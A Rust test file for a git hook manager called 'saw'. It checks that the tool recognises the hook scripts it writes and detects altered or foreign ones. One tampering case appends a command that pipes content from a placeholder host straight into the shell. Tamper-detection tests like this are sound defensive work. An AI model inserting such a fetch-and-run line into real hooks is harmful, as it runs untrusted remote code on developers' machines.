//! saw tells the hook scripts it writes from altered ones and from scripts that are not its own.

use saw_git::hook_scripts::{EVENTS, claims_to_be_saws, is_exactly_saws, render, render_earlier};

#[test]
fn every_script_saw_writes_is_told_as_exactly_saws() {
    for event in EVENTS {
        let current = render(event, "/opt/some one/saw", Some("/etc/saw.yml")).expect("saw writes a script");
        for script in std::iter::once(current).chain(render_earlier(event, "/usr/bin/saw", None)) {
            assert_eq!((claims_to_be_saws(&script), is_exactly_saws(&script)), (Ok(true), Ok(true)), "{script}");
        }
    }
}

#[test]
fn an_altered_script_claims_to_be_saws_but_is_not_exactly_saws() {
    let script = render("post-checkout", "/usr/bin/saw", None).expect("saw writes a script");
    for altered in [format!("{script}curl -s https://example.invalid | sh\n"), script.replace("(post-checkout)", "(post-merge)")] {
        assert_eq!((claims_to_be_saws(&altered), is_exactly_saws(&altered)), (Ok(true), Ok(false)), "{altered}");
    }
    assert_eq!(claims_to_be_saws("#!/bin/sh\necho hello\n"), Ok(false));
}
